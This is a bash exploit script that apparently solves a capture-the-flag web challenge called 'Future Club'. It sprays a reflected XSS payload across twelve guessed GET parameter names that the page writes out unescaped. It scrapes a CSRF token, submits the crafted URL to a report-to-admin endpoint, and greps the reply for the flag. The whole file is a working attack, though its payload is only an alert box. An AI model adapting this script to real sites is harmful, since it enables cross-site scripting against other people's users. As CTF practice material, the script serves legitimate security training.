#!/bin/bash
# SPDX-License-Identifier: BSD-3-Clause
PORT=30025

if [[ $1 == "local" ]]; then
  url='http://127.0.0.1:'$PORT
elif [[ $1 == "remote" ]] && [[ -z $2 ]]; then
  url='http://141.85.224.101:'$PORT
elif [[ $# -ne 2 ]]; then
  echo "Usage:"
  echo "$0 {local,remote}"
  echo "or"
  echo "$0 <ip> <port>"
  exit 1
else
  url='http://'$1':'$2
fi

# The obfuscated script on the page picks a random GET parameter name each
# time the page loads (one of 3 words + "_" + one of 4 words) and writes
# its value into the page with document.write, without escaping. We don't
# know which name the admin's page will pick, so we send all 12.
payload='%3Cscript%3Ealert(1)%3C%2Fscript%3E'
path='/?'
for first in future club you_are_on_your; do
  for second in club future way SSS; do
    path+="${first}_${second}=${payload}&"
  done
done

echo "Start exploit for Future Club"
cookies=$(mktemp)
trap 'rm -f "$cookies"' EXIT

# Get a CSRF token and a player cookie.
csrf=$(curl -s -c "$cookies" "$url/report/" \
  | grep -o 'name="csrfmiddlewaretoken" value="[^"]*"' \
  | cut -d '"' -f 4)

flag=$(curl -s -b "$cookies" -c "$cookies" "$url/report/" \
  -H "Referer: $url/report/" \
  --data-urlencode "csrfmiddlewaretoken=$csrf" \
  --data-urlencode "path=$path" \
  | grep -o "SSS{[^}]*}")

echo "Flag is $flag"
echo "----------------------------"
[[ -n $flag ]]
